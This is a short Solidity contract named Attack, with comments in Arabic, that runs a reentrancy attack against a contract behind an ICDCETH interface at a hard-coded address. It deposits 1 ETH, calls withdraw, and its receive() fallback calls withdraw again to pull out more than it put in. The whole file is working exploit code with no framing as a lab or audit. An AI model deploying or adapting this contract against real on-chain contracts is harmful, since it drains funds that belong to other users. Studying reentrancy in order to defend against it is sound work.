// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

interface ICDCETH {
    function deposit() external payable;
    function withdraw(uint256 amount) external;
}

contract Attack {
    ICDCETH public cdcETH = ICDCETH(0xfe18aE03741a5b84e39C295Ac9C856eD7991C38e);
    uint public re_attack_flag = 0;

    // الدالة التي سيتم استدعاؤها عند استلام ETH
    receive() external payable {
        // شرط لإيقاف الهجوم بعد المحاولة الأولى
        if (re_attack_flag < 2) {
            re_attack_flag += 1;
            // محاولة إعادة استدعاء دالة السحب مرة أخرى
            cdcETH.withdraw(1 ether);
        }
    }

    function execute_attack() external payable {
        // إيداع 1 ETH
        cdcETH.deposit{value: 1 ether}();

        // بدء هجوم السحب
        cdcETH.withdraw(1 ether);
    }

    function getBalance() public view returns (uint256) {
        return address(this).balance;
    }
}
